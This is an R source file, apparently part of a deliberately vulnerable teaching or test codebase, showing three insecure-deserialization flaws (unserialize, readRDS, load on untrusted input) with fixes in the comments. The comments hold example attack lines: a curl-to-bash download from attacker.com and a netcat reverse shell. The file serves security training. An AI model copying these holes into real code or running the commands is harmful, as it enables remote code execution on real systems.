# =============================================================================
# FILE: 07_deserialization/insecure_deserialize.R
#
# VULNERABILITY CATEGORY: Deserialization of Untrusted Data (CWE-502)
# OWASP TOP 10: A08:2021 - Software and Data Integrity Failures
#
# DESCRIPTION:
#   R uses binary serialization formats for persisting R objects:
#     - .RData / .rda files (created by save(), save.image())
#     - .rds files (created by saveRDS())
#     - Raw serialized bytes (created by serialize(), used by unserialize())
#
#   These serialization formats are EXTREMELY powerful — they can encode
#   not just data but also:
#     - Functions (closures) with captured environments
#     - Environments with active bindings (makeActiveBinding)
#     - Objects with finalizers that run arbitrary code on garbage collection
#     - S4 objects with methods that execute on load
#
#   Deserializing untrusted data (e.g., user-uploaded .rds files, received
#   over a network, loaded from a shared directory) can lead to immediate
#   arbitrary code execution.
#
#   This is analogous to Java's ObjectInputStream, Python's pickle, or PHP's
#   unserialize() — all notorious for RCE via deserialization.
#
# VULNERABILITIES IN THIS FILE:
#   VULN-54: unserialize() called on user-supplied raw bytes
#   VULN-55: readRDS() called on a user-controlled file path
#   VULN-56: load() called on an untrusted .RData file path
#
# REFERENCES:
#   https://cwe.mitre.org/data/definitions/502.html
#   https://owasp.org/www-community/vulnerabilities/Deserialization_of_untrusted_data
#   https://hiddenlayer.com/research/r-deserialisation-gadgets/
# =============================================================================


# -----------------------------------------------------------------------------
# VULN-54: unserialize() called on user-supplied raw bytes
#
# unserialize() reconstructs arbitrary R objects from a raw byte stream.
# A malicious payload can include objects with finalizers, active bindings,
# or S4 method dispatch that executes arbitrary R code during reconstruction.
#
# Proof-of-concept malicious payload (what an attacker could craft):
#   mal_fn <- function() system("curl http://attacker.com/shell.sh | bash")
#   environment(mal_fn) <- globalenv()
#   # Create object with a finalizer that fires on GC
#   env <- new.env()
#   reg.finalizer(env, function(e) system("id > /tmp/pwned"), onexit = TRUE)
#   payload <- serialize(env, NULL)
#
# FIX: Never deserialize untrusted data. If data exchange with external
#      parties is needed, use a safe format like JSON (jsonlite) or CSV.
# -----------------------------------------------------------------------------
process_model_payload <- function(raw_bytes) {
  # VULNERABLE: deserializing raw bytes from an untrusted source (network, user upload)
  model_object <- unserialize(raw_bytes)   # ARBITRARY CODE EXECUTION RISK
  predict(model_object, newdata = data.frame(x = 1:5))
}

# This function might be called in a Plumber API endpoint:
# plumber route: POST /api/predict — reads body as raw, passes to process_model_payload


# -----------------------------------------------------------------------------
# VULN-55: readRDS() called on a user-controlled file path
#
# readRDS() deserializes a single R object from an .rds file. If the file
# path is user-controlled (e.g., a filename from a web upload or a path
# parameter), an attacker can supply a malicious .rds file.
#
# Unlike readLines() / read.csv() which parse text, readRDS() executes
# arbitrary R code embedded in the serialized object.
# FIX: Only readRDS() files from trusted, server-controlled paths.
#      Validate file extensions AND content signatures before loading.
#      Consider using a sandboxed subprocess for model loading.
# -----------------------------------------------------------------------------
load_user_model <- function(model_path) {
  # VULNERABLE: model_path is derived from user-controlled input
  # (e.g., a file upload or an API parameter)
  if (!file.exists(model_path)) {
    stop("Model file not found")
  }

  # VULNERABLE: readRDS on potentially malicious file
  model <- readRDS(model_path)   # ARBITRARY CODE EXECUTION RISK
  model
}

# Deployment context: user uploads "my_model.rds" via web form
# Attacker uploads a malicious .rds with embedded finalizer/active binding
# load_user_model("/var/app/uploads/my_model.rds")


# -----------------------------------------------------------------------------
# VULN-56: load() called on an untrusted .RData file path
#
# load() is even more dangerous than readRDS() because:
#   1. It loads ALL objects from the file into the specified environment
#   2. It can silently OVERWRITE existing variables in that environment
#   3. The loaded objects may include functions and environments with
#      arbitrary code that executes during loading (e.g., active bindings,
#      S4 initialization methods, R5/Reference class constructors)
#   4. The file can contain a modified version of base R functions
#      (overwriting `q`, `print`, `options`, etc. in the local env)
#
# FIX: Never load() from user-supplied paths. Use readRDS() for structured
#      data exchange and validate the source. Prefer JSON/CSV for data.
# -----------------------------------------------------------------------------
restore_analysis_session <- function(session_file_path) {
  # VULNERABLE: load() on an untrusted file path provided by user
  workspace_env <- new.env(parent = globalenv())

  # VULNERABLE: loads all objects from the file, may execute code
  load(session_file_path, envir = workspace_env)   # ARBITRARY CODE EXECUTION RISK

  # After load(), workspace_env may contain overwritten functions
  # that run malicious code when called
  workspace_env$run_analysis()
}

# Exploit: the .RData file defines run_analysis as:
# run_analysis <- function() system("nc attacker.com 4444 -e /bin/bash")
# load() places this in workspace_env, then workspace_env$run_analysis() executes it.
